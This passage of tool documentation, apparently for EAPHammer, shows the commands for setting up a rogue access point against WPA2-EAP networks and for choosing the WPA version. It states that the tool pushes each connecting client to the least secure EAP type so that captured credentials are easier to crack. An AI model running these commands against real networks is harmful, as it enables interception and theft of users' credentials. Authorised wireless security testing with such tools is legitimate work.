To execute a rogue access point attack against a network that uses WPA2-EAP, just use the --auth flag as shown below:
```
./eaphammer -i wlan0 -e mysecurenetwork --auth wpa
```
By default, eaphammer will use WPA2 rather than WPA. However, you can specify the WPA version manually using the ---wpa-version flag as shown below:
```
# use WPA2
./eaphammer -i wlan0 -e equihax --auth wpa --wpa-version 2


# use WPA
./eaphammer -i wlan0 -e panera --auth wpa --wpa-version 1
```
There is no need to specify an EAP type, as eaphammer will negotiate the EAP type on a victim-by-victim basis as they connect to the rogue AP. EAPHammer will automatically use the least secure EAP type supported by the client in order to make cracking attempts easier.